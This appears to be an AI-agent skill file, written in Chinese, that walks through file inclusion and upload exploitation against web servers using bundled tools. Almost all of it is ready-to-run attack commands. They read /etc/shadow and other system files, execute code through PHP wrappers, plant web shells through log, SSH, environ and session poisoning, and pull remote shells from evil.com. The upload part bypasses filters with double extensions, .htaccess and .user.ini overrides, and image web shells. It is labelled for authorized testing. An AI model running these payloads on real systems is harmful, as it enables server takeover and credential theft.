---
name: skill_m2arhk
title: 文件包含利用
description: 文件包含与上传利用分析流程，覆盖 LFI/RFI、PHP wrapper、日志注入、文件上传风险、链式利用和自动化辅助工具。Use when assessing file inclusion or upload vulnerabilities in authorized security testing.
---

# 📂 文件包含与上传利用 (File Inclusion & Upload Exploitation)

## 概述
利用文件包含漏洞（LFI/RFI）读取敏感文件或执行代码，利用文件上传漏洞获取服务器控制权。


## 内置工具路径

工具目录：`userData/mopmonk_tools/`
- Windows：`subfinder.exe`、`httpx.exe`、`katana.exe`、`ffuf.exe`、`nuclei.exe`、`curl.exe`
- sqlmap：用捆绑 Python 执行 `userData/mopmonk_python/sqlmap/sqlmap.py`
- 先确认当前应用 userData，再拼接上述相对路径，不要写死盘符

## 核心技能

### 1. LFI基础利用

```bash
# 基础路径遍历
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=../../../etc/passwd"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=../../../../etc/shadow"

# Windows文件读取
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=../../../windows/win.ini"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=../../../windows/system32/drivers/etc/hosts"

# 读取源代码（PHP filter wrapper）
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=php://filter/convert.base64-encode/resource=index.php"
# 解码base64结果
echo "PD9waHA..." | base64 -d

# 读取多级目录
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=php://filter/convert.base64-encode/resource=../../config/database.php"
```

### 2. PHP Wrapper利用

```bash
# php://filter - 文件读取
# 单文件读取
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=../../etc/passwd
php://filter/convert.base64-encode/resource=config.php

# 链式过滤器（压缩/编码组合）
php://filter/zlib.deflate/convert.base64-encode/resource=index.php

# php://input - POST写入PHP代码
userData/mopmonk_tools/curl.exe -s -X POST "https://example.com/page?file=php://input" \
  -d "<?php system('id'); system('ls -la'); ?>"

# php://input - 写WebShell
userData/mopmonk_tools/curl.exe -s -X POST "https://example.com/page?file=php://input" \
  -d "<?php file_put_contents('shell.php', '<?php system(\$_GET[\"cmd\"]); ?>'); ?>"

# data:// - 直接执行代码
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+"

# expect:// - 命令执行（需要expect扩展）
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=expect://id"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=expect://ls -la"
```

### 3. 日志注入GetShell

```bash
# Apache访问日志注入
# 1. 向User-Agent写入PHP代码
userData/mopmonk_tools/curl.exe -s -A "<?php system(\$_GET['cmd']); ?>" "https://example.com/"

# 2. 包含日志文件
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=/var/log/apache2/access.log&cmd=id"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=/var/log/httpd/access_log&cmd=id"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=/var/log/nginx/access.log&cmd=id"

# 3. 获取WebShell
userData/mopmonk_tools/curl.exe -s -A "<?php file_put_contents('/var/www/html/shell.php', '<?php system(\$_GET[\"cmd\"]); ?>'); ?>" "https://example.com/"
userData/mopmonk_tools/curl.exe -s "https://example.com/shell.php?cmd=id"

# SSH日志注入
# 1. 向SSH日志注入
ssh "<?php system(\$_GET['cmd']); ?>@target.com"

# 2. 包含SSH日志
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=/var/log/auth.log&cmd=id"

# /proc/self/environ注入
# 1. 构造请求(User-Agent写入PHP)
userData/mopmonk_tools/curl.exe -s -A "<?php system(\$_GET['cmd']); ?>" "https://example.com/cgi-bin/test.cgi"

# 2. 包含environ文件
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=/proc/self/environ&cmd=id"
```

### 4. 远程文件包含 (RFI)

```bash
# 基础RFI
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=http://evil.com/webshell.txt"
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=https://evil.com/shell.php"

# 使用参数传递命令
userData/mopmonk_tools/curl.exe -s "http://evil.com/shell.txt?cmd=id"

# RFI配合URL编码
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=http://evil.com/shell%3Fcmd=id"

# SMB共享包含（Windows）
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=\\\\192.168.1.100\\share\\shell.php"
```

### 5. 文件上传GetShell

```bash
# 基础文件上传
userData/mopmonk_tools/curl.exe -s -F "file=@shell.php" https://example.com/upload.php

# 扩展名绕过
# 双扩展名
userData/mopmonk_tools/curl.exe -s -F "file=@shell.php.jpg" https://example.com/upload.php

# 使用%00截断（PHP < 5.3.4）
userData/mopmonk_tools/curl.exe -s -F "file=@shell.php%00.jpg" https://example.com/upload.php

# .htaccess文件上传 - 允许执行任意文件
userData/mopmonk_tools/curl.exe -s -F "file=@.htaccess;filename=.htaccess" \
  --data-binary $'AddType application/x-httpd-php .jpg\n' \
  https://example.com/upload.php

# 上传.user.ini（PHP-FPM）
userData/mopmonk_tools/curl.exe -s -F "file=@.user.ini" \
  --data-binary "auto_prepend_file=shell.jpg" \
  https://example.com/upload.php

# 图片马制作
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
# 或直接追加
echo '<?php system($_GET["cmd"]); ?>' >> image.jpg

# SVG文件上传XSS
userData/mopmonk_tools/curl.exe -s -F "file=@xss.svg" https://example.com/upload.php
# xss.svg内容:
# <?xml version="1.0" encoding="UTF-8"?>
# <svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>

# ZIP解压目录遍历
# 创建包含符号链接的ZIP
ln -s /etc/passwd link
zip --symlinks malicious.zip link
```

### 6. 文件包含链式攻击

```bash
# 配合临时文件（PHP文件上传时）
# PHP上传文件会在/tmp/phpXXXXXX生成临时文件
# 需要竞态条件包含

# PHP Session文件包含
# 1. 发送请求创建Session
userData/mopmonk_tools/curl.exe -s -c cookies.txt "https://example.com/page?file=php://filter/convert.base64-encode/resource=index.php"

# 2. 在Session中注入payload
# 发送包含payload的POST请求
userData/mopmonk_tools/curl.exe -s -b cookies.txt -X POST -d "username=<?php system('id'); ?>" "https://example.com/login.php"

# 3. 包含Session文件
userData/mopmonk_tools/curl.exe -s "https://example.com/page?file=/tmp/sess_SESSIONID"

# phpinfo + LFI 组合利用
# 1. 通过phpinfo找到临时文件路径
# 2. 在文件被删除前包含它
# 使用自动化脚本: https://github.com/ianxtianxt/LFI-phpinfo
```

### 7. LFI自动化工具

```bash
# LFISuite
python lfisuite.py
# 选择选项: 1 (扫描)

# Kadimus
kadimus -u "https://example.com/page?file="

# LFIHunter
lfihunter -l targets.txt
```

## 常见包含路径速查

| 系统 | 文件路径 |
|:---|:---|
| Linux | /etc/passwd, /etc/shadow, /etc/issue, /proc/version |
| Linux | /var/log/apache2/access.log, /var/log/nginx/access.log |
| Linux | /proc/self/environ, /proc/self/fd/0-50 |
| Linux | /etc/php.ini, /etc/httpd.conf, /etc/nginx/nginx.conf |
| Windows | C:\boot.ini, C:\windows\win.ini, C:\windows\system32\drivers\etc\hosts |
| Windows | C:\windows\php.ini, C:\windows\system32\inetsrv\metabase.xml |
| Windows | C:\Program Files\Apache Group\Apache2\conf\httpd.conf |

## 常用工具

| 工具 | 用途 | 路径 |
|:---|:---|:---|
| curl | LFI/RFI/上传手工验证 | `userData/mopmonk_tools/curl.exe` |
| ffuf | 参数和文件名枚举 | `userData/mopmonk_tools/ffuf.exe` |
| nuclei | 文件包含/上传模板 | `userData/mopmonk_tools/nuclei.exe` |


## 参考资源
- [PayloadsAllTheThings - File Inclusion](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion)
- [PHP Filter Chain Generator](https://github.com/synacktiv/php_filter_chain_generator)
- [HackTricks - File Inclusion](https://book.hacktricks.xyz/pentesting-web/file-inclusion)